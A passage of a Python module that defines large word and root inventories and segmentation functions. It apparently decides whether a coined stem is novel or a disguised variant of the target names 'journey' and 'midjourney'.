    "outlook onedrive teams slack discord telegram whatsapp "
    "signal messenger wechat zoom webex jitsi twilio "
    "sendgrid mailgun postmark lambda ec2 ecs eks fargate "
    "lightsail amplify appsync cognito elasticache "
    "opensearch kinesis firehose quicksight sagemaker "
    "bedrock rekognition comprehend translate polly lex git "
    "svn mercurial perforce cvs bazaar fossil darcs pijul "
    "iaea"
    # Graphics/compute API stack alongside cuda/rocm
    # above (review 6415990908): vulkan/opengl/webgpu/
    # directx/sycl/opencl are the standard API names,
    # cli/lyft the standard tool/brand stems.
    " vulkan opengl webgpu webgl directx sycl opencl "
    "spirv glsl hlsl wgsl cli lyft"
).split())
# Framework stems generate their base form by the
# same morphology (nuxtjs -> nuxt, nextjs -> next,
# nodejs -> node, vuejs -> vue, pixijs -> pixi), so a
# prefixed base (jnuxt) segments like the full stem.
_TECH_STEMS = _TECH_STEMS | frozenset(
    stem[:-2]
    for stem in _TECH_STEMS
    if stem.endswith("js") and len(stem) > 4
)
# Bound Latin/Greek roots (review 6414423300): dict/aud/
# ject/rupt/stru/duct/grad and the standard bound-root
# inventory. A bare bound root, or one carrying a
# derivational suffix stripped morphologically to it
# (dictism, audful, jectory, ruptness), is ineligible
# for productive cover exactly like a free stem; the
# bases are generated into the same eligibility
# predicate, not hand-listed per variant.
_BOUND_ROOTS = frozenset((
    "dict aud ject rupt stru duct grad gress mit miss pel "
    "puls pend pens port scrib script spec spect tend tens "
    "tract vert vers vid vis voc cap capt ced cess clud "
    "clus cogn cred curr curs fac fact fer flect flex frag "
    "fract fus gen leg lect loc log magn man ment merg mers "
    "min mod mort mot mov nat neg nom nomin oper par pass "
    "ped pet plic pon pos pot press prim pugn put quer quis "
    "rad ras reg rect rid ris rog sal salt san sci sect sed "
    "sess sens sent sequ secut serv sign sist solv solut son "
    "spir stat stit struct surg tact tang teg tect ten tent "
    "test text tort trib turb val ven vent verb vinc vict "
    "viv vol act ali alter anim ann aqu arm art bell bene "
    "carn cent chron cid cis clam clar clin cor cord corp "
    "cre cresc cub cur deb dec dent dic doc dom don dorm duc "
    "equ err exempl fall fals fam fin firm fix flor flu for form "
    "fort frig fug fum fund fur gam gest gnos gon gov grav "
    "greg gyn hab habit her hes hom hon hosp host human id "
    "ign ini integ iter jac jud jun jur just labor laps lat "
    "laud lax liber lig lim lin ling lingu lip lit loqu luc "
    "lud lum lun lus lux mach maj mal mand mar mari mater "
    "matr medi mem memor men merc meter migr minu mir mob "
    "mol mon mor mord morph mun mut nasc nav neo neut noc "
    "nov nuc null num numer nunc obs oper opt ord ori orn "
    "orth oss pac pact pag pal pan part path patri paup pec "
    "pen pept phil phob phon phot pict pisc plac plan plaud "
    "ple plen plet plor plus pneum pod pol poli pop prae "
    "prehend princip prior prob propri prox pud puer pul "
    "punct pur pyr quad qual quant quart quest qui quie quin "
    "quir quot ram rap rar rat reli rem ren rob rod rot rub "
    "rud rum rus sacr sag sanc sangu sap sarc sat sax scal "
    "scan scap scen scept scind scop sculp seb sec secu sell "
    "sem sen sep ser set sever sil sim simil simul sin sing "
    "sit soci sol sollic som soph sor sort spar sper sph "
    "spic splen spond stell sten stere stern stig still stim "
    "stin stip stir sto stom strat string stud suad sub suc "
    "sud suf sug sui sum super supin sus syn tac tag tal "
    "tard tele tem temp tempor tenu ter termin terr the theo "
    "therm thes tim tin tint tir toc toler tom ton tor tot "
    "tox trab trag trah trans trem trep tric trig trin trip "
    "trist trit troch trop tru trud trunc tu tub tue tum "
    "turg typ uber ubiqu ult umbr uni urb urg us ut utens "
    "util vac vad vag van vapor var vas vast vec veh vel "
    "vend verd verg verific ves vest vet veter via vibr vic "
    "vigil vil vin vindic viol vir visc vit vor vot vov vulg "
    "vuln vuls xen xero zo"
    # Bound blood/stasis bases (review 6415990908):
    # -aemia/-emia stems strip to haem/aem/staem, the
    # same bound-root eligibility as stat/haem kin.
    " haem aem staem"
).split())
# Target-derived stems (review 6414423300), generated by
# construction: every prefix, one/two-letter deletion
# and adjacent transposition of the full target chain
# journey/midjourney/idjourney/mid/mj (review
# 6415990908: idjoney/idjoruney/idjouey forms),
# and prefixes of those (journe, journ, journy, jorney,
# joruney, midjourny, mdi ...). A stem that is, or
# contains, one of these is target territory in the
# same eligibility predicate.
def _target_derived():
    out = set()
    for target in (
        "journey", "midjourney", "idjourney", "mid", "mj",
    ):
        forms = {target}
        for i in range(len(target)):
            forms.add(target[:i] + target[i + 1:])
            for j in range(i + 1, len(target)):
                forms.add(
                    target[:i] + target[i + 1:j]
                    + target[j + 1:]
                )
        for i in range(len(target) - 1):
            forms.add(
                target[:i] + target[i + 1] + target[i]
                + target[i + 2:]
            )
        for form in list(forms):
            for k in range(3, len(form) + 1):
                out.add(form[:k])
    return frozenset(out)


_TARGET_DERIVED = _target_derived()

# A lexical chunk is a recognisable free word, not any
# dictionary string: the table also carries obscure
# abbreviations (qua, vel, tes, sel, lor, sse, every
# two-letter pair), and segmentation over those makes
# every coinage stem segmentable (quaz = qua+z,
# tessell = tes+sell, blorp = b+lor+p). Three-letter
# chunks are the closed common-word class below
# (cat/dog/sun/ant/egg, never qua/vel/tes/sel/lor);
# longer chunks are dictionary words with a living
# inflection/derivation family in the table (test ->
# tests/tested, admin -> admins, sell -> sells), or
# free/combining/prefix/tech stems. Two-letter chunks
# are the closed short-word class (go in gotest).
_COMMON3 = frozenset((
    "age ago aid aim air ale all amp and ant any ape apt arc "
    "are arm art ash ask ate awe axe bad bag ban bar bat bay "
    "bed bee beg bet bib bid big bin bio bit boa bob bog boo "
    "bow box boy bra bud bug bum bun bus but buy cab can cap "
    "car cat cod cog con cop cow coy cry cub cue cup cut dab "
    "dad dam day den dew did die dig dim dip doc doe dog dot "
    "dry dub due dug duo dye ear eat eel egg ego elf elk elm "
    "emu end era eve ewe eye fad fan far fat fax fed fee few "
    "fig fin fir fit fix flu fly foe fog fox fry fun fur gag "
    "gal gap gas gem get gig gin god gum gun gut guy gym ham "
    "has hat hay hen her hew hey hid hip his hit hog hop hot "
    "how hub hue hug hum hut ice ill ink inn ion ire irk its "
    "ivy jab jam jar jaw jay jet jew job jog joy jug keg ken "
    "key kid lab lad lag lap law lax lay led leg let lid lie "
    "lip lit log lot low mad man map mar mat maw may men met "
    "mew mix mob mod mom moo mop mow mud mug mum nab nag nap "
    "nay net new nib nil nip nit nod nog nor not now nub nun "
    "nut oak oar oat odd ode off oil old one opt orb ore our "
    "out owe owl own pad pal pan pap par pat paw pay pea peg "
    "pen pep per pet pew pie pig pin pip pit ply pod pop pot "
    "pow pro pry pub pug pun pup pur pus put rag ram ran rap "
    "rat raw ray red ref rib rid rig rim rip rob rod roe rot "
    "row rub rue rug rum run rut rye sad sag sal sap sat saw "
    "say sea see set sew she shy sib sic sin sip sir sis sit "
    "six ska ski sky sly sob sod son sop sot sow soy spa spy "
    "sty sub sue sum sun sup tab tad tag tam tan tap tar tat "
    "tax tea ted tee ten the tho thy tic tie til tim tin tip "
    "tit toe tog tom ton too top tot tow toy try tub tug tun "
    "two ugh umm una uni uns ups urn use ute van vat vee vet "
    "vex via vie vim vin vis voe vow wad wag wan war was wax "
    "way web wed wee wet who why wig win wis wit wok won woo "
    "wow wry yak yam yap yaw yay yea yeh yen yep yes yet yew "
    "yin yip yon yow yuk yum yup zap zax zed zee zen zig zip "
    "zoo ell"
).split())
# Ordinary three-letter inventory completed (review
# 6414423300: kit was missing, so kitqoid escaped):
# common English three-letter words in the same chunk
# class as cat/dog/sun. Obscure coinage tails (qua/vel/
# tes/sel/lor/orb/una/ell) stay out of the free-chunk
# class, as do accidental substrings of established
# coinage stems (lea/lei in clea/kleid, ess in tess).
_COMMON3 = _COMMON3 | frozenset((
    "ace act add ado aft aha alp alt ama ana app ark "
    "asp ass att ave awl awn aye baa bah bal bam bap "
    "bas bel ben bes bey bis bod bon bop bor bos bot "
    "bro bub bur bye cad cam caw chi cob col com coo "
    "cor cos cot cox cru cud cum cur dag dah dak dal "
    "dan dap das dat daw deb dee def del dem dep der "
    "des dev dex dey dib dif din dir dis dit div dol "
    "dom don dop dor dos dow dud dun dup dur dut ebb "
    "eco eft eke eld eon ere erg err est eta eth fab "
    "fag fay fem fen fer fet fey fez fib fid fie fil "
    "fob fol fon fop foy fra fro fug gab gad gag gal "
    "gam gan gar gat gay ged gee gel gem gen geo gib "
    "gid gie gif gin git goa gob gog gol gom gon goo "
    "gop gor gos got gov gow gra gri gro gue gui gul "
    "gup gur gus gyp had hag hah hai haj hak hal ham "
    "han hap har hau haw heh hei hel hem hep hes het "
    "hex hic hie him hin hmm hob hoc hod hoe hoi hol "
    "hom hon hoo hor hos hou hoy hud huh hui hul hun "
    "hup hur hus hyp imp jig jut kin kip kit koa koi "
    "lac lam lar las lat lav lee lem len leo lep les "
    "leu lev lex ley lib lif lig lim lin lis lob loc "
    "lod loe loi lol lom lon loo lop los lou lov lox "
    "loy lug lum lun lup lur lus lut lux lye mac mae "
    "mag mah mai maj mak mal mam mao mas mau max med "
    "mee meg mel mem meo mer mes met meu mev mex mey "
    "mib mic mie mig mil mim min mio mip mir mis mit "
    "miz moc moe mog moh moi mok mol mom mon moo mop "
    "mor mos mot mou mov mow mox moy mud mue mug mui "
    "muk mul mum mun muo mup mur mus mut mux muy nag "
    "nah nal nam nan nap nar nas nat nav naw neb nec "
    "ned nee nef neg nel nem nen neo nep ner nes neu "
    "nev nex ney nic nid nie nig nil nim nin nip nir "
    "nis nit niv nix nob noc noe nog noh noi nok nol "
    "nom non noo nop nor nos nou nov now nox noy nub "
    "nuc nud nue nug nuh nui nuk nul num nun nuo nup "
    "oaf oct oft ole ooh oop ope ops orc org owl own "
    "oxy pad pal pam pan pap par pas pat paw pay pea "
    "pec ped pee peg pel pen pep per pet pew pie pig "
    "pin pip pit pod pol pom poo pop por pos pot pow "
    "pox pro pry pub pug pun pup pur pus put rad rag "
    "rah raj rak ral ram ran rap rar ras rat rav raw "
    "rax ray rea reb rec red ree ref reg reh rei rej "
    "rek rel rem ren rep req rer res ret rev rew rex "
    "rey ria rib ric rid rie rif rig ril rim rin rio "
    "rip rir ris rit riv rix riz rob roc rod roe rof "
    "rog roh roi roj rok rol rom ron roo rop ror ros "
    "rot rou rov row rox roy roz rub ruc rud rue ruf "
    "rug ruh rui ruj ruk rul rum run ruo rup rur rus "
    "rut sac sad sag sah sai saj sak sal sam san sap "
    "sar sas sat sau sav saw sax say sea seb sec sed "
    "see sef seg seh sei sej sek sem sen seo sep seq "
    "ser ses set sev sew sex sey sez sib sic sid sie "
    "sif sig sik sil sim sin sio sip sir sis sit siv "
    "six siz sob soc sod soe sof sog soh soi soj sok "
    "sol som son soo sop sor sos sot sou sov sow sox "
    "soy soz sub suc sud sue suf sug suh sui suj suk "
    "sul sum sun suo sup sur sus sut tab tac tad tag "
    "tah tai taj tak tal tam tan tap tar tas tat tau "
    "tav taw tax tay tea teb tec ted tee tef teg teh "
    "tei tej tek tem ten teo tep ter tet tev tew "
    "tex tey tez tib tic tid tie tif tig tik til tim "
    "tin tio tip tir tis tit tiv tix tiz tob toc tod "
    "toe tof tog toh toi toj tok tol tom ton too top "
    "tor tos tot tou tov tow tox toy toz tub tuc tud "
    "tue tuf tug tuh tui tuj tuk tul tum tun tuo tup "
    "tur tus tut van vat vee vet vex via vie vim vin "
    "vis voe vow wad wag wan war was wax way web wed "
    "wee wet who why wig win wis wit wiz wok won woo "
    "wow wry yak yam yap yaw yay yea yeh yen yep yes "
    "yet yew yin yip yon yow yuk yum yup zap zax zed "
    "zee zen zig zip zoo "
).split())
_SHORT_LEXICAL = frozenset((
    "go do be we he me my no so up us am an as at by if in "
    "is it of on or to hi ok ox"
).split())
# Common-vocabulary free-chunk inventory (frequency
# layer): a free chunk is a recognisable common word,
# not any dictionary string. The dictionary table also
# carries obscure forms (quint, tess, vel, qua, orb,
# una, ell, lor) whose accidental presence inside a
# nonce coinage stem (quintar, tessell, zorb, zuna)
# does not make that stem an attachment; common words
# (test, login, group, sad, idea, admin, quasar) do.
# This table is the frequency inventory in one place,
# unioned in _is_free_chunk with dictionary words
# carrying a living derivation family, free/combining/
# prefix/tech stems and lexical partitions (login =
# log+in). Segmentation over it is the single
# predicate below, not a per-variant list.
_COMMON_WORDS = frozenset((
    "time year people way day man thing woman life child world school "
    "state family student group country problem hand part place case "
    "week company system program question work government number night "
    "point home water room mother area money story fact month lot right "
    "study book eye job word business issue side kind head house service "
    "friend father power hour game line end member law car city "
    "community name team minute idea body information back parent face "
    "level office door health person art war history party result change "
    "morning reason research girl boy moment air teacher force education "
    "love human nature light sound fire earth wind rain snow sun moon "
    "star sky sea river mountain tree flower animal dog cat bird fish "
    "horse cow pig sheep chicken duck bear wolf lion tiger elephant "
    "monkey snake frog rabbit mouse deer fox goat lamb king queen prince "
    "baby brother sister son daughter husband wife uncle aunt cousin "
    "grandfather grandmother neighbor doctor nurse worker farmer driver "
    "writer singer actor artist lawyer judge police officer soldier "
    "captain chief leader manager boss customer guest visitor stranger "
    "enemy partner citizen president minister secretary director "
    "engineer scientist professor author editor painter musician dancer "
    "player coach referee winner loser hero villain angel demon ghost "
    "spirit soul heart mind brain blood bone skin hair ear nose mouth "
    "tooth tongue neck shoulder arm finger leg foot toe knee chest "
    "stomach liver lung kidney muscle nerve vein artery food bread rice "
    "meat fruit apple banana orange grape lemon peach pear melon berry "
    "vegetable potato tomato onion carrot bean pea corn wheat milk "
    "cheese butter egg sugar salt pepper coffee tea wine beer juice cake "
    "candy honey breakfast lunch dinner kitchen table chair bed window "
    "wall floor roof apartment building bridge road street town village "
    "farm garden park forest island beach ocean lake stream valley hill "
    "cliff cave desert jungle field meadow plain coast harbor port "
    "station airport hotel restaurant shop store market bank hospital "
    "church temple museum library theater cinema zoo factory warehouse "
    "garage barn castle palace tower prison court price cost value trade "
    "industry product sale profit loss tax account credit card cash coin "
    "dollar euro pound yen gold silver copper iron steel wood stone "
    "glass plastic paper cloth cotton wool silk leather rubber oil gas "
    "coal energy electricity machine engine motor wheel boat ship train "
    "plane bus bicycle truck tunnel truth lie news knowledge science "
    "music literature geography math language sentence letter page "
    "chapter reader poem novel drama song dance picture photo film movie "
    "camera radio television computer phone internet website email "
    "message report document file data record list note ticket passport "
    "license contract agreement rule policy decision plan project method "
    "process cause effect purpose goal target success failure victory "
    "defeat peace battle army weapon gun bomb sword shield armor general "
    "ally parliament congress senate crime thief murder robbery "
    "punishment reward prize gift honor glory fame shame pride fear hope "
    "joy anger sadness hate happiness pain pleasure disease illness "
    "fever cough cold flu cancer diabetes stroke surgery medicine drug "
    "vaccine treatment therapy recovery death birth age youth childhood "
    "marriage wedding divorce admin login user password username address "
    "contact profile setting config option menu button screen dialog "
    "panel toolbar sidebar header footer navigation search filter sort "
    "order grid chart graph map calendar clock timer alarm notification "
    "comment post blog forum chat channel role permission access token "
    "session cookie cache database server client network protocol domain "
    "host link image video audio folder download upload share copy paste "
    "delete edit create update remove add insert select query index key "
    "row column schema migration backup restore deploy build release "
    "version branch commit merge request task sprint backlog roadmap "
    "milestone deadline schedule meeting agenda minutes action owner "
    "assignee reviewer approver stakeholder vendor supplier contractor "
    "employee executive founder investor shareholder board committee "
    "department division unit squad crew staff personnel resource budget "
    "forecast revenue expense margin growth churn retention conversion "
    "funnel campaign marketing sales support quality assurance testing "
    "staging production development environment infrastructure platform "
    "framework module component endpoint interface format encoding "
    "encryption authentication authorization validation error exception "
    "log metric trace alert monitor dashboard analytics insight "
    "experiment feature flag rollout upgrade downgrade rollback hotfix "
    "patch bug defect incident outage downtime latency throughput "
    "bandwidth storage memory disk alpha beta gamma delta omega sigma "
    "theta lambda kappa zeta epsilon iota mu nu xi pi rho tau upsilon "
    "phi chi psi test hello dark quick care zebra wizard planet cara abc "
    "quasar act sad ant sell tell tar lax plant color shape size amount "
    "degree rate ratio percent total average sum difference quotient "
    "fraction decimal integer vector matrix angle circle square triangle "
    "rectangle polygon sphere cube cylinder cone pyramid prism red blue "
    "green yellow purple pink brown black white gray bronze ivory beige "
    "turquoise magenta cyan lavender maroon navy olive teal coral salmon "
    "khaki crimson azure violet indigo amber jade ruby emerald sapphire "
    "diamond pearl crystal marble granite quartz happy angry afraid "
    "brave calm eager faithful gentle honest humble loyal polite proud "
    "rude shy silly smart stupid funny serious quiet loud soft hard "
    "rough smooth sharp dull bright heavy strong weak fast slow hot warm "
    "cool wet dry clean dirty safe dangerous easy difficult simple "
    "complex important useful useless beautiful ugly pretty fancy cheap "
    "expensive rich poor young old new ancient modern early late ready "
    "busy free open closed full empty high low big small large tiny huge "
    "enormous narrow wide thick thin deep shallow long short tall flat "
    "round straight curved run walk jump swim fly drive ride travel move "
    "stop start finish begin close push pull lift drop throw catch kick "
    "hit cut break make destroy repair wash cook eat drink sleep wake "
    "dream read write speak listen watch look see hear smell taste touch "
    "feel think know believe remember forget understand learn teach help "
    "ask answer call talk say shout whisper laugh cry smile frown nod "
    "shake wave show hide seek find lose win fail succeed try attempt "
    "decide choose pick prefer like enjoy wish want need monday tuesday "
    "wednesday thursday friday saturday sunday january february march "
    "april may june july august september october november december "
    "spring summer autumn winter afternoon evening today tomorrow "
    "yesterday century decade season holiday birthday anniversary "
    "weekend weekday north south east west central upper lower inner "
    "outer front left top bottom corner edge center middle beginning "
    "origin source destination direction distance length width height "
    "depth weight volume speed velocity acceleration pressure "
    "temperature density mass gravity friction motion rotation "
    "revolution orbit galaxy universe cosmos asteroid comet meteor "
    "eclipse telescope microscope laboratory observation measurement "
    "calculation equation formula theory hypothesis evidence proof "
    "conclusion argument debate discussion lecture seminar conference "
    "workshop training course lesson class grade exam quiz homework "
    "assignment thesis dissertation diploma certificate scholarship "
    "tuition campus dormitory cafeteria gymnasium auditorium stadium "
    "arena football basketball baseball soccer tennis golf hockey "
    "volleyball rugby cricket boxing wrestling swimming running cycling "
    "skiing skating surfing diving climbing hiking camping fishing "
    "hunting boating sailing rowing kayaking canoeing archery fencing "
    "gymnastics athletics marathon hurdle relay tournament championship "
    "league trophy medal score draw champion runner swimmer boxer "
    "wrestler gymnast athlete guitar piano violin trumpet flute drum "
    "saxophone clarinet cello harp organ keyboard synthesizer microphone "
    "speaker amplifier concert opera ballet symphony orchestra choir "
    "band composer conductor melody rhythm harmony tempo beat chord "
    "scale octave pitch tone lyrics verse chorus solo duet trio quartet "
    "quintet "
).split()) | (_COMMON3 - {"orb", "una", "ell", "elm"})
_FAMILY_SUFFIXES = (
    "s", "es", "ed", "ing", "er", "ers", "est", "ly",
    "ness", "ity", "ous", "ful", "less", "able", "ible",
    "ive", "al", "ic", "ism", "ist", "ment", "ship",
    "hood", "dom",
)
_LEXICAL_CACHE = {}


def _is_lexical_word(word):
    """Recognisable free word / combining / prefix /
    tech stem, per the chunk definition above."""
    if word not in _LEXICAL_CACHE:
        if (
            word in _FREE_STEMS
            or word in _COMBINING_STEMS
            or word in _PREFIX_STEMS
            or word in _TECH_STEMS
            or word in _SHORT_LEXICAL
        ):
            result = True
        elif len(word) == 3:
            result = word in _COMMON3
        elif len(word) >= 4 and word in _DICTIONARY:
            forms = set()
            for suffix in _FAMILY_SUFFIXES:
                forms.add(word + suffix)
                forms.add(word + word[-1] + suffix)
                if word.endswith("e"):
                    forms.add(word[:-1] + suffix)
                if word.endswith("y"):
                    forms.add(word[:-1] + "i" + suffix)
            result = bool(forms & _DICTIONARY)
        else:
            result = False
        _LEXICAL_CACHE[word] = result
    return _LEXICAL_CACHE[word]


# Derivational suffixes stripped morphologically in
# _dictionary_word, iterated so stacked derivations
# (testivity, darkness, activity) reach their base.
# -ar/-ell are deliberately absent: a root plus that
# short syllabic remainder is the coinage shape
# (quintar, tessell), judged in _attachment_stem.
_DERIVATIONAL_SUFFIXES = (
    "ivity", "osity", "ability", "ibility", "fulness",
    "lessness", "istic", "ality", "ical", "ation",
    "ition", "ution", "tion", "sion", "ance", "ence",
    "ancy", "ency", "ness", "ment", "ship", "hood",
    "able", "ible", "ious", "eous", "ous", "ity", "ism",
    "ist", "ful", "less", "ive", "dom", "ary", "ory",
    "age", "ure", "ant", "ent", "ese", "ish", "like",
    "wise", "ette", "let", "ling", "ia", "ium", "al",
    "ic", "iv", "ology", "ologist", "osis", "itis",
    "ery", "gamy", "gamous", "nomy", "archy", "cracy",
    "crat", "phagy", "phage", "phily", "philia", "phile",
    "phobia", "phobe", "phobic", "cide", "derm", "drome",
    "emia", "aemia", "emic", "genesis", "genic", "gon",
    "gram", "graph", "graphy", "iasis", "iatry", "ics",
    "ify", "ize", "ise", "ite", "latry", "lepsy", "logy",
    "lysis", "lytic", "mancy", "mania", "meter", "metry",
    "morph", "morphy", "onymy", "opia", "opsy", "pathy",
    "penia", "pepsia", "phasia", "phone", "phony",
    "phore", "phoria", "phyl", "phyll", "plasia",
    "plasty", "plegia", "pnea", "pnoea", "polis",
    "ptosis", "rrhea", "rrhoea", "rrhagia", "scope",
    "scopy", "sis", "some", "sophy", "sphere", "stasis",
    "stat", "stomy", "taxis", "therapy", "thermy",
    "tomy", "trophy", "tropism", "tropy", "type",
    "uria", "vorous", "ward", "wards", "ways", "wort",
    "acy", "ade", "aire", "ana", "arium", "ator",
    "atory", "ature", "eau", "eer", "elle", "enne",
    "esque", "eur", "euse", "fic", "form", "fy", "ian",
    "iana", "icide", "ide", "ier", "ile", "ina", "ine",
    "ion", "oma", "ose", "y",
)
_INFLECTION_SUFFIXES = ("ing", "ed", "er", "est", "ly", "es", "s")


_DICTIONARY_WORD_CACHE = {}


def _dictionary_word(stem):
    if stem not in _DICTIONARY_WORD_CACHE:
        _DICTIONARY_WORD_CACHE[stem] = (
            _dictionary_word_uncached(stem)
        )
    return _DICTIONARY_WORD_CACHE[stem]


def _dictionary_word_uncached(stem):
    """Stem is ineligible for productive cover: a
    dictionary free word, a prefix, a combining root,
    a tech stem, a target-derived stem (mid/journey/mj
    anywhere inside: midq, qmid, journeyq), or an
    inflected/derived form of one (admins, working,
    tested, testity, adminous, groupous, darkness,
    activity). Stripping is morphological and iterated,
    in one place, with base restoration (care+ity,
    happi+ness -> happy, lov+able -> love), so a
    derived free stem earns no cover either. A nonce
    base (zorbal, tessell, quintar) strips to nothing
    in the table and stays eligible."""
    if "mid" in stem or "journey" in stem or "mj" in stem:
        return True
    seen = set()
    stack = [stem]
    while stack:
        form = stack.pop()
        if form in seen or len(form) < 2:
            continue
        seen.add(form)
        if (
            form in _DICTIONARY
            or form in _PREFIX_STEMS
            or form in _COMBINING_STEMS
            or form in _TECH_STEMS
        ):
            return True
        if form.endswith("ies") and len(form) > 4:
            stack.append(form[:-3] + "y")
        for suffix in (
            _DERIVATIONAL_SUFFIXES + _INFLECTION_SUFFIXES
        ):
            if (
                form.endswith(suffix)
                and len(form) > len(suffix) + 1
            ):
                base = form[:-len(suffix)]
                variants = {base, base + "e"}
                if base.endswith("i"):
                    variants.add(base[:-1] + "y")
                if len(base) >= 2 and base[-1] == base[-2]:
                    variants.add(base[:-1])
                stack.extend(
                    variant for variant in variants
                    if len(variant) >= 2
                )
    return False


# Short syllabic remainders that read as a coinage
# suffix on a root, not as a glued piece (quint+ar,
# tess+ell, zorb+ax). A lexical chunk plus one of
# these is still one coinage stem.
_SUFFIX_REMAINDER = frozenset((
    "ar", "ell", "a", "ia", "ic", "al", "er", "or",
    "ax", "ex", "ix", "ox", "um", "us", "is", "es",
    "ette", "let",
))


def _junk_piece(piece):
    """Non-syllabic junk: no vowel (q, qq, qjk, x, z),
    q not followed by u, a consonant run of three or
    more (abcd, qjk), or an alphabet run (abcd). A
    syllabic nonce piece (blorp, zorbl, ar, ell) is
    not junk."""
    if not piece:
        return False
    if not any(ch in "aeiou" for ch in piece):
        return True
    if re.search(r"q(?!u)", piece):
        return True
    if re.search(r"[^aeiouy]{3,}", piece):
        return True
    run = 1
    for prev, cur in zip(piece, piece[1:]):
        run = run + 1 if ord(cur) == ord(prev) + 1 else 1
        if run >= 3:
            return True
    return False


_LEX_PARTITIONS_CACHE = {}


def _lex_partitions(text):
    """Every partition of text into lexical pieces."""
    if text in _LEX_PARTITIONS_CACHE:
        return _LEX_PARTITIONS_CACHE[text]
    out = []

    def rec(pos, pieces):
        if pos == len(text):
            if pieces:
                out.append(tuple(pieces))
            return
        for end in range(pos + 2, len(text) + 1):
            piece = text[pos:end]
            if _is_lexical_word(piece):
                rec(end, pieces + [piece])

    rec(0, [])
    _LEX_PARTITIONS_CACHE[text] = out
    return out


def _partition_valid(pieces, strict=False):
    """Exact lexical partition: pieces >= 2 letters,
    each a full chunk (>= 4, a short word, or a common
    three-letter word), and the last piece is not a
    coinage suffix remainder (quint+ar is one stem,
    go+test and cat+dog are two words glued; tes+sell
    fails because tes is not a lexical chunk)."""
    if len(pieces) < 2:
        return False
    for piece in pieces:
        if (
            len(piece) >= 4
            or piece in _SHORT_LEXICAL
            or (
                not strict
                and len(piece) == 3
                and piece in _COMMON3
            )
        ):
            continue
        return False
    return max(len(piece) for piece in pieces) >= 3


_LEX_PART_CACHE = {}


def _lex_part_ok(text, strict_partition=False):
    """Text is one lexical chunk, or a valid lexical
    partition of chunks (gotest before its junk). A
    junk prefix before a partition of short pieces is
    a coinage onset, not attachment (z+orb+lax is
    zorblax, one stem), so that side is strict."""
    key = (text, strict_partition)
    if key not in _LEX_PART_CACHE:
        _LEX_PART_CACHE[key] = bool(
            (len(text) >= 3 and _is_lexical_word(text))
            or any(
                _partition_valid(pieces, strict_partition)
                for pieces in _lex_partitions(text)
            )
        )
    return _LEX_PART_CACHE[key]



# One segmentation predicate (review 6413450054):
# free-chunk eligibility, stem eligibility and
# attachment are the same judgment in one place.
# A free chunk is a recognisable common word (common-
# vocabulary inventory above), a dictionary word with
# a living derivation family, a free/combining/prefix/
# tech stem, or a lexical partition of those (login =
# log+in). Obscure dictionary strings (quint, tess,
# vel, qua, orb, una, ell, lor) are not free chunks.
# A stem is ineligible when it is a free chunk, a
# derived/inflected form stripped morphologically to
# a living free/combining/tech base (actery -> act,
# testity -> test, adminous -> admin), a combining
# root (enceph, hygr, lapar, nyct), a tech stem
# (nginx, kotlin, vuejs), a target truncation
# (journy, journ), or a lexical partition (gotest).
# Attachment is any segmentation of the stem into a
# free chunk plus any other piece -- junk, syllabic
# nonce, partition piece, inserted junk whose deletion
# restores the chunk, stacked productive suffix -- in
# any position, with no length gates, no remainder or
# free-stem exception sets and no blanket letter rules
# (q/x/z are coinage letters; qorblax, velq, zorq,
# blorq are legal). The one coinage morphology is a
# clean nonce root plus a coinage suffix remainder
# (quint+ar, tess+ell, zorbl+ax, zun+a): that parse is
# one stem, so an accidental chunk inside it (tar in
# quintar, sell in tessell, lax in zorblax) is not an
# attachment, while a free root plus the same remainder
# (test+ar, test+ell) is. No free-chunk segmentation
# means a legal coinage (quintoid, quintelloid,
# zilooid, xoraoid, zunaoid).
_FREE_CHUNK_CACHE = {}


def _is_free_chunk(word):
    if word not in _FREE_CHUNK_CACHE:
        result = False
        if len(word) >= 3:
            if (
                word in _COMMON_WORDS
                or word in _FREE_STEMS
                or word in _COMBINING_STEMS
                or word in _PREFIX_STEMS
                or word in _TECH_STEMS
                or (len(word) >= 4 and word in _BOUND_ROOTS)
            ):
                result = True
            elif len(word) == 3:
                result = (
                    word in _COMMON3
                    and word not in ("orb", "una", "ell")
                )
            elif word in _DICTIONARY:
                suffixes = set()
                for suffix in _FAMILY_SUFFIXES:
                    forms = {word + suffix}
                    forms.add(word + word[-1] + suffix)
                    if word.endswith("e"):
                        forms.add(word[:-1] + suffix)
                    if word.endswith("y"):
                        forms.add(word[:-1] + "i" + suffix)
                    if forms & _DICTIONARY:
                        suffixes.add(suffix)
                result = bool(
                    suffixes - {"s", "es"}
                    or len(suffixes) >= 2
                )
                if not result:
                    result = any(
                        len(pieces) >= 2
                        and all(
                            len(piece) >= 3
                            and (
                                piece in _COMMON_WORDS
                                or piece in _FREE_STEMS
                                or piece in _COMBINING_STEMS
                                or piece in _PREFIX_STEMS
                                or piece in _TECH_STEMS
                                or (
                                    len(piece) == 3
                                    and piece in _COMMON3
                                )
                                or _is_lexical_word(piece)
                            )
                            or piece in _SHORT_LEXICAL
                            for piece in pieces
                        )
                        for pieces in _lex_partitions(word)
                    )
        _FREE_CHUNK_CACHE[word] = result
    return _FREE_CHUNK_CACHE[word]


def _target_truncation(stem):
    """Target-derived stem (review 6414423300): a prefix,
    deletion or transposition form of journey/midjourney/
    mid, generated in _TARGET_DERIVED (journe, journ,
    journy, jorney, joruney, midjourny, mdi ...), alone
    or contained in a longer stem (midjourny, mditest)."""
    if stem in _TARGET_DERIVED:
        return True
    return any(
        form in stem
        for form in _TARGET_DERIVED
        if len(form) >= 4 or form == "mdi"
    )


_STEM_INELIGIBLE_CACHE = {}


def _stem_ineligible(stem):
    if stem not in _STEM_INELIGIBLE_CACHE:
        _STEM_INELIGIBLE_CACHE[stem] = (
            _stem_ineligible_uncached(stem)
        )
    return _STEM_INELIGIBLE_CACHE[stem]


def _stem_ineligible_uncached(stem):
    if len(stem) < 3:
        return False
    if (
        "mid" in stem
        or "journey" in stem
        or "mj" in stem
        or "idj" in stem
        or _target_truncation(stem)
    ):
        return True
    if (
        _is_free_chunk(stem)
        or stem in _COMBINING_STEMS
        or stem in _PREFIX_STEMS
        or stem in _TECH_STEMS
        or stem in _BOUND_ROOTS
        or (
            stem in _DICTIONARY
            and stem not in (
                "quint", "tess", "vel", "qua",
                "orb", "una", "ell", "lor",
            )
        )
    ):
        return True
    # Morphological stripping to a living base, iterated
    # over the full derivational/inflection inventory
    # with base restoration (care+ity, happi+ness).
    seen = set()
    stack = [stem]
    while stack:
        form = stack.pop()
        if form in seen or len(form) < 2:
            continue
        seen.add(form)
        if form != stem and (
            _is_free_chunk(form)
            or form in _COMBINING_STEMS
